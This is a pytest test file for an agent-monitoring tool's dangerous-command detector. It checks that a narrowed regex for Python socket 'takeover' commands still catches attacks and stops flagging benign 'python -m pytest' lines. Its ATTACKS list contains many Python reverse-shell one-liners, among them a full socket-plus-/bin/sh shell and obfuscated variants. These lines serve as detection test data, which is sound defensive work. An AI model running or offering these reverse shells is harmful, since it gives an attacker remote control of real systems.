"""Sprint 49: the takeover socket pattern no longer fires on pytest runs.

develop's `python.*socket.*connect` matched `python -m pytest
tests/test_websocket.py -k reconnect` (fixtures/security_benign.jsonl,
class python_socket_words). Sprint 49 tightened it to `socket` as a whole
word followed by a connect call. Rule: the detection set on real attacks is
unchanged, so old and new agree on every attack line and on every command
in every fixture, except the listed benign lines.
"""

from __future__ import annotations

import json
import re
from datetime import datetime
from pathlib import Path

import pytest
import regex_corpus as corpus
import regex_frozen as frozen

from agentwatch import _regex
from agentwatch.detectors.security.privilege import DangerousCommandDetector
from agentwatch.parser.models import Action, ActionBuffer, ToolType

FIXTURES = Path(__file__).parent / "fixtures"

OLD = re.compile(frozen.TAKEOVER_SOCKET_DEVELOP, re.IGNORECASE)
OLD_TAKEOVER = re.compile(*frozen.TAKEOVER_DEVELOP)

ATTACKS = [
    # The two samples from the Sprint 49 task.
    "python -c \"import socket;s=socket.socket();s.connect(('10.0.0.1',4444))\"",
    "python3 -c 'import socket,os;...connect((...))'",
    # Classic reverse shells and the existing test / corpus lines.
    "python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,"
    "socket.SOCK_STREAM);s.connect((\"10.0.0.1\",1234));os.dup2(s.fileno(),0);"
    "subprocess.call([\"/bin/sh\",\"-i\"])'",
    "python -c 'import socket;s=socket.socket();s.connect((\"h\",1))'",
    "python -c 'import socket;s.connect()'",
    "python -c 'import socket; x=1; s.connect((h, 1))'",
    "python -c 'import pty,socket;s=socket.socket();s.connect((\"h\",1));pty.spawn(\"sh\")'",
    "python -c \"__import__('socket').socket().connect(('h',1))\"",
    "python -c 'from socket import *;s=socket();s.connect((\"h\",1))'",
    "python -c 'import socket;socket.create_connection((\"h\",1))'",
    "python -c 'import socket;s=socket.socket();s.connect_ex((\"h\",1))'",
    "PYTHON -C 'IMPORT SOCKET;S.CONNECT ((H,1))'",
    "/usr/bin/python2.7 -c 'import socket as so;x=so.socket();x.connect((\"h\",1))'",
    # QA round (PR #274): a reference to connect, not only a call.
    "python -c 'from socket import create_connection as cc;cc((\"h\",1))'",
    "python -c \"s=__import__('socket').socket();getattr(s,'connect')(('h',1))\"",
    "python -c 'import socket;s=socket.socket();c=s.connect;c((\"h\",1))'",
    "python -c 'import socket;s=socket.socket();s.connect ((\"h\",1))'",
    "python -c 'import asyncio;asyncio.run(asyncio.open_connection(\"h\",1))' # socket connect",
    "python3 -c \"exec('import socket,os\\ns=socket.socket();s.connect((\\\"1.2.3.4\\\",4444))')\"",
]

# Benign lines the old pattern matched and the new one does not.
FIXED = [
    "python -m pytest tests/test_websocket.py -k reconnect",
    "python -m pytest tests/test_socket.py -k reconnect",
    "python3 -m pytest tests/socket/ -k test_reconnect -x",
]


def _new() -> re.Pattern:
    return re.compile(frozen.TAKEOVER_SOCKET_SPRINT49, re.IGNORECASE)


def _fixture_commands() -> list[str]:
    out: list[str] = []

    def walk(node):
        if isinstance(node, dict):
            for k, v in node.items():
                if k == "command" and isinstance(v, str):
                    out.append(v)
                else:
                    walk(v)
        elif isinstance(node, list):
            for v in node:
                walk(v)

    for path in sorted(FIXTURES.rglob("*.jsonl")):
        for line in path.read_text(encoding="utf-8", errors="replace").splitlines():
            try:
                walk(json.loads(line))
            except ValueError:
                continue
    return out


def test_source_is_the_frozen_sprint49_pattern():
    assert frozen.TAKEOVER_SOCKET_SPRINT49 in DangerousCommandDetector.TAKEOVER_PATTERNS
    assert frozen.TAKEOVER_SOCKET_DEVELOP not in DangerousCommandDetector.TAKEOVER_PATTERNS
    # Only that alternative changed.
    expected = frozen.TAKEOVER_DEVELOP[0].replace(
        frozen.TAKEOVER_SOCKET_DEVELOP, frozen.TAKEOVER_SOCKET_SPRINT49)
    assert "|".join(DangerousCommandDetector.TAKEOVER_PATTERNS) == expected


def test_runs_on_re2():
    assert _regex.why_not_re2(frozen.TAKEOVER_SOCKET_SPRINT49, re.IGNORECASE) is None
    whole = "|".join(DangerousCommandDetector.TAKEOVER_PATTERNS)
    assert _regex.why_not_re2(whole, re.IGNORECASE) is None


@pytest.mark.parametrize("command", ATTACKS)
def test_attacks_still_match(command):
    assert OLD.search(command)
    assert _new().search(command)


@pytest.mark.parametrize("command", FIXED)
def test_pytest_lines_no_longer_match(command):
    assert OLD.search(command)
    assert not _new().search(command)


def test_bare_pytest_never_matched():
    # Without "python" neither pattern ever matched: the false alarm was the
    # `python -m pytest` form.
    line = "pytest tests/test_websocket.py -k reconnect"
    assert not OLD.search(line) and not _new().search(line)


def test_new_is_a_subset_of_old_on_fuzz():
    new = _new()
    lines = list(corpus.fuzz_lines()) + [
        "python x\nsocket.connect(", "python socket\n.connect(", "python -c 'socket\n'.connect(",
        "python websocket.connect(", "python _socket.connect(", "python socket.connect (",
    ]
    for line in lines:
        if new.search(line):
            assert OLD.search(line), line


def test_same_takeover_set_on_every_fixture_command():
    """Old and new takeover regexes agree on every command in every fixture
    (attack fixtures, benign corpus, benchmark sessions) except FIXED."""
    commands = _fixture_commands()
    assert len(commands) > 100
    new_takeover = re.compile("|".join(DangerousCommandDetector.TAKEOVER_PATTERNS), re.IGNORECASE)
    differ = sorted({c for c in commands
                     if bool(OLD_TAKEOVER.search(c)) != bool(new_takeover.search(c))})
    assert differ == ["python -m pytest tests/test_websocket.py -k reconnect"]


def _check(command: str):
    buf = ActionBuffer()
    buf.add(Action(timestamp=datetime(2026, 12, 3), tool_name="Bash", tool_type=ToolType.BASH,
                   success=True, command=command))
    return DangerousCommandDetector().check_many(buf)


@pytest.mark.parametrize("engine", ["re2", "re-windowed"])
def test_detector_signals(engine, monkeypatch):
    if engine == "re2" and not _regex.re2_available():
        pytest.skip("google-re2 not installed")
    if engine == "re-windowed":
        monkeypatch.setattr(_regex, "_import_re2", lambda: None)
    _regex._reset()
    try:
        for command in ATTACKS:
            assert [w.signal for w in _check(command)] == ["takeover_command"], command
        for command in FIXED:
            assert _check(command) == [], command
    finally:
        _regex._reset()
